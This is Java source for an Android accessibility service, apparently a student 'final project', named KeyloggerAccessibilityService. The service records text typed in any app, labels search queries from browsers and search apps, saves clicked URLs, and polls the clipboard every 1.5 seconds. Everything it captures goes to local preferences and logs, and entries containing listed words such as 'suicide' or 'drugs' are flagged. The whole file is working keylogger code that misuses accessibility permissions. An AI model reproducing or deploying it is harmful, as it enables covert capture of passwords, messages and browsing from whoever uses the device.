package com.example.finalproject;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.content.Context;
import android.content.SharedPreferences;
import android.os.Handler;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.Arrays;
import java.util.HashSet;
import java.util.Set;

public class KeyloggerAccessibilityService extends AccessibilityService {

    private static final String TAG = "Keylogger";

    private static final String PREFS_NAME = "KeystrokePrefs";
    private static final String KEY_KEYSTROKE_LOG = "keystrokeLog";
    private static final String KEY_COPY_LOG = "copyLog";
    private static final String KEY_SEARCH_LOG = "searchLog";
    private static final String KEY_BROWSER_HISTORY = "browserHistoryLog";
    private static final String KEY_INAPPROPRIATE_LOG = "inappropriateLog";

    private String lastCopiedText = "";
    private Handler handler = new Handler();


    private static final Set<String> BLACKLIST = new HashSet<>(Arrays.asList(
            "kill", "sex", "drugs", "suicide", "violence", "nude", "bomb"
    ));


    private final Runnable clipboardChecker = new Runnable() {
        @Override
        public void run() {
            ClipboardManager clipboard = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (clipboard != null && clipboard.hasPrimaryClip()) {
                ClipData clip = clipboard.getPrimaryClip();
                if (clip != null && clip.getItemCount() > 0) {
                    CharSequence copied = clip.getItemAt(0).getText();
                    if (copied != null && !copied.toString().equals(lastCopiedText)) {
                        lastCopiedText = copied.toString();
                        String entry = "Copied: " + copied + "\n";
                        Log.d(TAG, "📋 Copied: " + copied);

                        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                        String prev = prefs.getString(KEY_COPY_LOG, "");
                        prefs.edit().putString(KEY_COPY_LOG, prev + entry).apply();


                        checkForInappropriateWords(copied.toString());
                    }
                }
            }
            handler.postDelayed(this, 1500); // every 1.5s
        }
    };


    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            try {
                CharSequence typedText = event.getText().toString();
                String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";

                if (typedText != null && !typedText.toString().trim().isEmpty()) {
                    boolean isSearch =
                            packageName.toLowerCase().contains("search") ||
                                    packageName.toLowerCase().contains("google") ||
                                    packageName.toLowerCase().contains("youtube") ||
                                    packageName.toLowerCase().contains("chrome") ||
                                    packageName.toLowerCase().contains("browser");

                    String label = isSearch ? "SearchQuery" : "Typed";
                    String entry = label + ": " + typedText + " [" + packageName + "]\n";
                    Log.d(TAG, entry);

                    SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                    String key = isSearch ? KEY_SEARCH_LOG : KEY_KEYSTROKE_LOG;
                    String previous = prefs.getString(key, "");
                    prefs.edit().putString(key, previous + entry).apply();


                    checkForInappropriateWords(typedText.toString());
                }
            } catch (Exception e) {
                Log.e(TAG, "Error reading typed text: ", e);
            }
        }


        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_CLICKED || event.getEventType() == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            AccessibilityNodeInfo nodeInfo = event.getSource();
            if (nodeInfo != null && nodeInfo.getText() != null) {
                String clickedText = nodeInfo.getText().toString();
                if (clickedText.startsWith("http://") || clickedText.startsWith("https://")) {
                    Log.d(TAG, "🌐 Browser URL Clicked: " + clickedText);

                    SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                    String prevHistory = prefs.getString(KEY_BROWSER_HISTORY, "");
                    prefs.edit().putString(KEY_BROWSER_HISTORY, prevHistory + clickedText + "\n").apply();
                }
            }
        }
    }


    private void checkForInappropriateWords(String text) {
        for (String badWord : BLACKLIST) {
            if (text.toLowerCase().contains(badWord)) {
                SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                String previous = prefs.getString(KEY_INAPPROPRIATE_LOG, "");
                String entry = "⚠️ Detected: \"" + badWord + "\" in -> " + text + "\n";
                prefs.edit().putString(KEY_INAPPROPRIATE_LOG, previous + entry).apply();
                Log.d(TAG, entry);
                break;
            }
        }
    }

    @Override
    public void onInterrupt() {
        handler.removeCallbacks(clipboardChecker);
        Log.d(TAG, "Accessibility Service Interrupted");
    }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        Log.d(TAG, "KeyloggerAccessibilityService Connected");

        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes =
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED |
                        AccessibilityEvent.TYPE_VIEW_CLICKED |
                        AccessibilityEvent.TYPE_VIEW_FOCUSED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_ALL_MASK;
        info.notificationTimeout = 100;
        setServiceInfo(info);

        handler.post(clipboardChecker);
    }
}